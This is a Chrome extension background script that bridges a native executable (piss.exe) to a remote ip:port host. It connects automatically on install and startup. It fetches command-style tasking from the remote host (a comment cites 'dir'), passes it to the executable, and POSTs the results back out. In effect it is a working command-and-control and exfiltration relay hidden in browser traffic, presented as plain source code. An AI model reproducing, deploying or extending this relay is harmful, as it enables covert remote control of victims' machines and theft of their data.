const piss = {};

piss.port = null;
piss.target = null;

piss.connect = function () {
  if (piss.port !== null)
    return;
  try {
    piss.port = chrome.runtime.connectNative('piss_loader');
    if (piss.port === null || typeof piss.port.postMessage !== 'function') {
      piss.port = null;
      return;
    }
    piss.port.onMessage.addListener(piss.recv);
    piss.port.onDisconnect.addListener(piss.closed);
    console.log('[piss] connected to piss.exe');
  } catch (e) {
    piss.port = null;
  }
};

piss.send = function (data) {
  if (piss.port === null)
    return;
  piss.port.postMessage({ 'd': data });
  console.log('[piss] -> exe:', data);
};

/*
** native host -> extension
**   {"c": "ip:port"} : store target, fetch GET http://ip:port/
**   {"d": ...}       : exe result -> POST back to the target
*/
piss.recv = function (msg) {
  console.log('[piss] <- exe:', msg);
  if (msg.c !== undefined && msg.c !== null) {
    piss.target = String(msg.c);
    piss.fetchTarget();
    return;
  }
  if (msg.d !== undefined)
    piss.post(msg.d);
};

piss.fetchTarget = async function () {
  var target = piss.target;
  var body;

  if (target === null)
    return;
  try {
    const res = await fetch('http://' + target + '/');
    body = await res.text();
    console.log('[piss] GET ' + target + ' -> ' + body.length + ' bytes');
  } catch (e) {
    console.log('[piss] GET ' + target + ' failed: ' + e);
    body = '[piss] fetch failed: ' + e;
  }
  piss.send(piss.unwrap(body));
};

/*
** bridge answers {"d":"dir"}; strip its wrapper so the exe receives
** {"d":"dir"} instead of {"d":"{\"d\":\"dir\"}"} (double-wrapped).
*/
piss.unwrap = function (body) {
  try {
    const parsed = JSON.parse(body);
    if (parsed && parsed.d !== undefined && typeof parsed.d === 'string')
      return (parsed.d);
  } catch (e) {
    /* not json -> send raw */
  }
  return (body);
};

piss.post = async function (data) {
  if (piss.target === null) {
    console.log('[piss] POST skipped, no target yet');
    return;
  }
  try {
    const res = await fetch('http://' + piss.target + '/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ d: data })
    });
    console.log('[piss] POST ' + piss.target + ' -> ' + res.status);
  } catch (e) {
    console.log('[piss] POST ' + piss.target + ' failed: ' + e);
  }
};

piss.closed = function (port) {
  var err;

  err = chrome.runtime.lastError ? chrome.runtime.lastError.message : '(unknown)';
  console.log('[piss] native host disconnected:', err);
  piss.port = null;
};

chrome.runtime.onMessage.addListener(function (msg, sender, reply) {
  if (msg.source !== 'piss-page')
    return;
  if (msg.action === 'connect') {
    piss.connect();
    if (piss.port === null) {
      reply({ error: 'connect failed' });
      return (true);
    }
  }
  if (msg.action === 'send') {
    piss.connect();
    piss.send(msg.d);
  }
});

chrome.action && chrome.action.onClicked.addListener(function (tab) {
  piss.connect();
});

chrome.runtime.onInstalled.addListener(piss.connect);
chrome.runtime.onStartup.addListener(piss.connect);
piss.connect();
